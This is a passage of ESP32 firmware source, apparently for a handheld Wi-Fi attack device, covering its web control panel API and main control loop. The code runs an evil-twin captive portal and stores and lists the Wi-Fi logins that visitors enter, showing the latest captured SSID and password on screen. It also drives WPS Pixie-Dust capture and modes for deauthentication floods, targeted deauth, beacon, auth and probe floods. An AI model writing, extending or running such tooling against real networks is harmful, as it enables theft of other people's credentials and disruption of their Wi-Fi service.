        server.send(200, "application/json", "{\"ok\":true}");
      }
    } else if (server.hasArg("stop")) {
      if (gWpsState == WPS_RUN) {
        wpsPixieStop();
        server.send(200, "application/json", "{\"ok\":true}");
      } else if (gWpsState == WPS_SCAN) {
        wpsScanStop("wps scan stopped");
        server.send(200, "application/json", "{\"ok\":true}");
      } else {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"not capturing\"}");
      }
    } else {
      String j = "[";
      int n = wpsCount();
      bool first = true;
      for (int i = 0; i < n; i++) {
        WpsAp w;
        if (!wpsGet(i, w)) continue;
        if (strcmp(w.ssid, "(hidden)") == 0) continue;
        if (!first) j += ",";
        first = false;
        j += "{\"i\":" + String(i) + ",\"s\":\"" + jsonEscape(String(w.ssid)) + "\",\"c\":" +
             String(w.ch) + ",\"r\":" + String(w.rssi) + ",\"f\":" +
             String(w.flags) + "}";
      }
      j += "]";
      server.send(200, "application/json", j);
    }
  });

  server.on("/api/savedLogins", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.arg("clear") == "1") {
      Preferences p;
      bool cleared = false;
      if (p.begin("cydsavedLogins", false)) {
        cleared = p.remove("log");
        p.end();
      }
      for (int i = 0; i < gVisitorCount; i++) gVisitors[i].done = false;
      gVisitorCount = 0;
      gPortalHits = 0;
      wifi_tests::railClear();
      if (sdMount()) SD.remove("/cyd-log.txt");
      server.send(200, "application/json",
                  cleared ? "{\"ok\":true,\"cleared\":true}"
                          : "{\"ok\":true,\"cleared\":false}");
      return;
    }
    String j = "[";
    Preferences p;
    if (p.begin("cydsavedLogins", true)) {
      String log = p.getString("log", "");
      p.end();
      int start = 0;
      bool first = true;
      while (start < (int)log.length()) {
        int nl = log.indexOf('\n', start);
        if (nl < 0) nl = log.length();
        String line = log.substring(start, nl);
        if (line.length()) {
          if (!first) j += ",";
          first = false;
          j += "\"" + jsonEscape(line) + "\"";
        }
        start = nl + 1;
      }
    }
    j += "]";
    server.send(200, "application/json", j);
  });

  server.on("/api/bright", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    int v = server.arg("v").toInt();
    if (v < 0) v = 0;
    if (v > 255) v = 255;
    if (v < 24) v = 24;
    if (gUi) gUi->setBrightness((uint8_t)v);
    Preferences p;
    if (p.begin("cydset", false)) {
      p.putUChar("bright", (uint8_t)v);
      p.end();
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  auto setHotspotPass = []() {
    if (!pairOk()) {
      server.send(403, "application/json", "{\"ok\":false}");
      return;
    }
    String v = server.hasArg("plain") ? server.arg("plain") : server.arg("v");
    v.trim();
    bool good = v.length() >= 8 && v.length() <= 10;
    for (size_t i = 0; good && i < v.length(); i++) {
      char c = v[i];
      if (c < 0x21 || c > 0x7e) good = false;
    }
    if (!good) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"8-10 printable characters, no spaces\"}");
      return;
    }
    Preferences p;
    bool ok = false;
    if (p.begin("cydweb", false)) {
      p.putString("pass", v);
      p.end();
      ok = true;
    }
    server.send(200, "application/json", ok ? "{\"ok\":true}" : "{\"ok\":false}");
  };
  server.on("/api/pass", HTTP_POST, setHotspotPass);

  server.on("/api/reboot", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.send(200, "application/json", "{\"ok\":true}");
    server.client().flush();
    delay(250);
    ESP.restart();
  });

  server.on("/api/fun", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String m = server.arg("m");
    if (m == "globe") gFx = 1;
    else if (m == "radar") gFx = 2;
    else if (m == "color") gFx = 3;
    else { gFx = 0; gFxRestore = true; }
    if (m.length()) gFxAng = 0;
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/sd", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!sdMount()) {
      server.send(200, "application/json", "{\"ok\":false,\"free\":0,\"total\":0,\"files\":[]}");
      return;
    }
    uint64_t tot = (uint64_t)SD.totalBytes(), used = (uint64_t)SD.usedBytes();
    uint64_t fre = tot > used ? tot - used : 0;
    char head[96];
    snprintf(head, sizeof(head), "{\"ok\":true,\"free\":%llu,\"total\":%llu,\"files\":[",
             (unsigned long long)fre, (unsigned long long)tot);
    String j = head;
    File root = SD.open("/");
    File f = root.openNextFile();
    int n = 0;
    while (f && n < 100) {
      if (n) j += ",";
      j += "{\"n\":\"" + jsonEscape(String(f.name())) + "\",\"s\":" +
           String((uint32_t)f.size()) + ",\"d\":" +
           String(f.isDirectory() ? "true" : "false") + "}";
      f.close();
      f = root.openNextFile();
      n++;
    }
    // The loop stops at 100: report truncation instead of pretending it is all.
    if (f) f.close();
    root.close();
    j += "],\"more\":" + String(n >= 100 ? "true" : "false") + "}";
    server.send(200, "application/json", j);
  });

  server.on("/api/save", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!sdMount()) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"no card\"}");
      return;
    }
    bool ok = false;
    File f = SD.open("/cyd-log.txt", FILE_APPEND);
    if (f) {
      int count = 0;
      Preferences p;
      if (p.begin("cydsavedLogins", true)) {
        String log = p.getString("log", "");
        p.end();
        for (size_t i = 0; i < log.length(); i++)
          if (log[i] == '\n') count++;
      }
      f.printf("\n=== append %lu s ===\nfirmware %s\n"
               "credentials on file: %d entries (not written to SD)\n",
               (unsigned long)(millis() / 1000), CYDRA_VERSION, count);
      f.close();
      ok = true;
    }
    server.send(200, "application/json",
                ok ? "{\"ok\":true}" : "{\"ok\":false,\"err\":\"write failed\"}");
  });


  server.onNotFound([]() { server.send(404, "text/plain", "no"); });
}

}  // namespace

void sdReleased() {
  gSdOk = false;
  gSdTried = false;
}

// --------------------------------------------------------------------------
// control(): bring up the phone AP and run the panel until TAP/BOOT
// --------------------------------------------------------------------------
void control(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  gMode = M_IDLE;
  gPortalOn = false;
  gPortalReq = false;
  gPortalStopReq = false;
  gScanPending = false;
  gScanCount = 0;
  gPt = PT_OFF;
  gPtFail = "";
  portENTER_CRITICAL(&gWpsMux);
  gWpsCount = 0;
  portEXIT_CRITICAL(&gWpsMux);
  gWpsState = WPS_OFF;
  gSent = 0;
  gMsg = "idle";
  gFx = 0;
  gFxRestore = false;
  gUi = &ui;

  wifi_ps_type_t ctrlPrevSleep = WiFi.getSleep();
  bool ctrlPrevReconn = WiFi.getAutoReconnect();
  String pass = readWebPass();
  WiFi.mode(WIFI_AP);
  WiFi.setSleep(false);
  gControlCh = 6;
  esp_wifi_get_mac(WIFI_IF_AP, gDefaultApMac);
  gDefaultMacValid = true;
  bool ap = WiFi.softAP("CYDRA-CONTROL", pass.c_str(), gControlCh, 0, 8);
  if (!ap) {
    t.fillScreen(C_BG);
    ui.header("WEB CTRL", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("AP FAILED", 12, 60, 3);
    ui.footer("TAP = BACK");
    while (!ui.exitRequested(true)) delay(10);
    ui.waitRelease(400);
    WiFi.mode(WIFI_OFF);
    WiFi.setSleep(ctrlPrevSleep);
    WiFi.setAutoReconnect(ctrlPrevReconn);
    gUi = nullptr;
    while (digitalRead(0) == LOW) delay(10);
    return;
  }

  gApOn = true;
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  syncHop();
  gPairCode = String(1000 + (esp_random() % 9000));
  beginApi();
  server.begin();   // every control() visit reopens the listener

  auto drawInfo = [&]() {
    t.fillScreen(C_BG);
    ui.header("WEB CTRL", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("SSID", 12, 42, 1);
    t.setTextColor(C_GREEN, C_BG);
    t.drawString("CYDRA-CONTROL", 12, 54, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PASSWORD", 12, 78, 1);
    t.setTextColor(C_TEXT, C_BG);
    t.drawString(pass.c_str(), 12, 90, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PANEL", 12, 116, 1);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString("http://192.168.4.1:8080", 12, 128, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PAIR CODE", 12, 176, 1);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString(gPairCode.c_str(), 12, 188, 3);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("dashboard asks once", 100, 194, 1);
    char lastS[40], lastP[40];
    if (wifi_tests::railNewest(lastS, sizeof(lastS), lastP, sizeof(lastP)) > 0) {
      char line[96], fit[96];
      snprintf(line, sizeof(line), "LAST %s / %s", lastS, lastP);
      ui.textFit(line, fit, sizeof(fit), W - 24, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(fit, 12, 152, 1);
    } else {
      t.drawString("Portal takes over the AP; control stays on :8080.", 12, 152, 1);
    }

    ui.footer("TAP / BOOT = STOP");
  };
  drawInfo();

  uint32_t lastDraw = 0;
  uint32_t lastTouch = 0;
  bool exitNow = false;
  while (!exitNow) {
    // Hot path: answer DNS before and after HTTP, service both servers every
    // iteration, and do not delay while the portal is live.
    if (gPortalOn) dns.processNextRequest();
    if (gPortalOn) portal.handleClient();
    if (ui.exitRequested()) { exitNow = true; break; }
    server.handleClient();
    if (ui.exitRequested()) { exitNow = true; break; }
    if (gPortalOn) dns.processNextRequest();
    if (gPortalReq) {
      gPortalReq = false;
      server.client().flush();
      delay(4);
      portalStart(gPortalReqIdx, gPortalReqTwin);
    }
    if (gPortalStopReq) {
      gPortalStopReq = false;
      server.client().flush();
      delay(4);
      portalStop();
      stopAll();
    }
    tick();
    if (ui.exitRequested()) { exitNow = true; break; }

    if (gFx && !gPortalOn) {
      fxFrame(ui);
      if (ui.exitRequested()) { exitNow = true; break; }
      delay(28);
    } else if (gFxRestore) {
      gFxRestore = false;
      drawInfo();
      if (ui.exitRequested()) { exitNow = true; break; }
      lastDraw = 0;
    } else if (millis() - lastDraw > (gPortalOn ? 1500u : 400u)) {
      lastDraw = millis();
      t.fillRect(0, 172, W, 50, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MODE", 12, 173, 1);
      t.setTextColor(gMode == M_IDLE ? C_MUTED : C_BAD, C_BG);
      const char *mode = gPortalOn ? "PORTAL"
                         : gMode == M_DEAUTH_ALL ? "DEAUTH FLOOD"
                         : gMode == M_DEAUTH_AP ? "TARGET DEAUTH"
                         : gMode == M_BEACON ? "BEACON"
                         : gMode == M_AUTH ? "AUTH FLOOD"
                         : gMode == M_PROBE_LOAD ? "PROBE FLOOD"
                         : gMode == M_RECON_PROBE ? "PROBE SNIFF"
                         : gMode == M_RECON_CHAN ? "CHANNEL MAP"
                         : gMode == M_RECON_IDS ? "DEAUTH IDS" : "IDLE";
      t.drawString(mode, 12, 181, 2);

      // Pair code stays on screen: the 400 ms refresh used to wipe it.
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("PAIR", 12, 199, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(gPairCode.c_str(), 48, 197, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("FRAMES", 190, 173, 1);
      t.setTextColor(C_AMBER, C_BG);
      char b[20];
      snprintf(b, sizeof(b), "%lu", (unsigned long)gSent);
      t.drawString(b, 190, 181, 2);

      t.setTextColor(C_MUTED, C_BG);
      snprintf(b, sizeof(b), "HITS %u", gPortalHits);
      t.drawString(b, 190, 199, 1);
      if (ui.exitRequested()) { exitNow = true; break; }
    }

    if (gPortalOn) {
      // Poll touch at 20 Hz while serving the portal; never block DNS/HTTP.
      if (millis() - lastTouch >= 50) {
        lastTouch = millis();
        if (ui.exitRequested(true)) { exitNow = true; break; }
      }
      yield();
    } else {
      if (millis() - lastTouch >= 25) {
        lastTouch = millis();
        if (ui.exitRequested(true)) { exitNow = true; break; }
      }
      delay(2);
    }
  }

  // Drain the held finger and drop the exit latch so it cannot replay as a
  // menu tap, then tear everything down in the right order.
  ui.waitRelease(400);
  gPortalReq = false;
  gPortalStopReq = false;
  if (gPortalOn) portalStop();
  stopAll();
  gApOn = false;
  WiFi.softAPdisconnect(true);
  portal.stop();
  dns.stop();
  server.stop();
  if (gSdOk) {
    SD.end();
    sdReleased();
  }
  WiFi.mode(WIFI_OFF);
  WiFi.setSleep(ctrlPrevSleep);
  WiFi.setAutoReconnect(ctrlPrevReconn);
  gMode = M_IDLE;
  gPortalOn = false;
  gUi = nullptr;
  while (digitalRead(0) == LOW) delay(10);
}

}  // namespace webui
